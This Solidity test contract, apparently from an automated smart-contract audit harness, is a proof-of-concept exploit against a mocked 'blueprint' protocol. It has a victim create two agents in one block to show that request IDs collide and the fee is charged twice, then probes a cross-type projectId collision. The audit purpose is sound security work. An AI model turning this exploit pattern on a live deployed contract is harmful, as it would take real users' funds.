// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L14_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    uint256 constant COST = 10 ether;
    string constant PROPOSAL = "ipfs://QmProposalBase64";
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(victim);
        _protocol(FEE_WALLET);
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
    }

    function _createAgent(string memory url) private returns (bytes32 req, bool ok) {
        vm.prank(victim);
        try blueprint.createAgentWithToken(projectId, PROPOSAL, address(0), url, address(mockToken)) returns (
            bytes32 r
        ) {
            return (r, true);
        } catch {
            return (0, false);
        }
    }

    function exploit() internal override {
        _setupProtocol();

        uint256 balBefore = mockToken.balanceOf(victim);

        // Step 1: victim creates an agent (pays fee) for projectId
        (bytes32 req1, bool ok1) = _createAgent("https://server1.example.com");
        assertTrue(ok1, "first createAgent failed in setup");

        // Step 2: same block, same projectId + base64Proposal, different serverURL
        (bytes32 req2, bool ok2) = _createAgent("https://server2.example.com");

        // Harmful outcome claimed: second call succeeds, requestIDs collide (index hardcoded 0),
        // victim is charged twice but only one request entry exists / can be finalized.
        assertTrue(ok2, "second createAgent reverted: no overwrite/lost-request possible");
        assertTrue(req1 == req2, "requestIDs do not collide");

        // victim paid twice for what aliases to a single request
        assertEq(mockToken.balanceOf(victim), balBefore - 2 * COST, "victim not charged twice");

        // both payments map to the same requestID entry -> only one finalizable request
        (, , bytes32[] memory deps) = blueprint.getProjectInfo(projectId);
        assertTrue(deps.length == 2, "expected two deployment ids recorded");

        // Cross-type probe (hypothesis L14): proposal request then agent creation on same projectId
        bytes32 pid2 = keccak256("cross-type-project");
        vm.prank(victim);
        try blueprint.createProjectIDAndProposalRequest(pid2, PROPOSAL, "https://server1.example.com") returns (
            bytes32 pReq
        ) {
            assertTrue(pReq != 0, "proposal request unexpectedly empty");
        } catch {
            assertTrue(false, "proposal request failed");
        }
        vm.prank(victim);
        try blueprint.createAgentWithToken(pid2, PROPOSAL, address(0), "https://server2.example.com", address(mockToken))
        returns (bytes32 dReq) {
            // if this succeeds, deployment overwrites/aliases proposal state for the shared projectId
            assertTrue(dReq != 0, "empty deployment requestID");
            assertTrue(false, "cross-type collision: agent creation succeeded on existing proposal projectId");
        } catch {}
    }
}
